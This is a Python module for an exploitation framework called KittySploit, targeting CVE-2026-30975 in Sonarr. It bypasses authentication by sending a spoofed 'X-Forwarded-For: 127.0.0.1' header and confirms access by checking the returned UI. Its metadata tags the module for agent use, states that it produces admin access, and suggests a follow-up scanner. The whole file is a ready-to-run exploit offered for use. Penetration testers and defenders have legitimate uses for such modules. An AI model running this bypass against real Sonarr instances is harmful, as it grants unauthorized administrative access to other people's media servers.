#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-30975 — Sonarr X-Forwarded-For authentication bypass."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Sonarr CVE-2026-30975 XFF bypass",
        "description": "Loads Sonarr UI with X-Forwarded-For: 127.0.0.1.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-30975"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-30975"],
        "tags": ["sonarr", "auth-bypass", "cve-2026-30975", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["admin_access"],
            "chain": {
                "suggested_followups": ["scanner/http/sonarr_cve_2026_30975_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            "/",
            headers={"X-Forwarded-For": "127.0.0.1"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("XFF bypass failed")
            return False
        body = r.text or ""
        if "window.Sonarr = {" not in body or "<title>Sonarr</title>" not in body:
            print_error("Sonarr UI markers missing")
            return False
        print_success("Sonarr UI accessible via X-Forwarded-For bypass")
        self.set_info(severity="high", cve="CVE-2026-30975")
        return True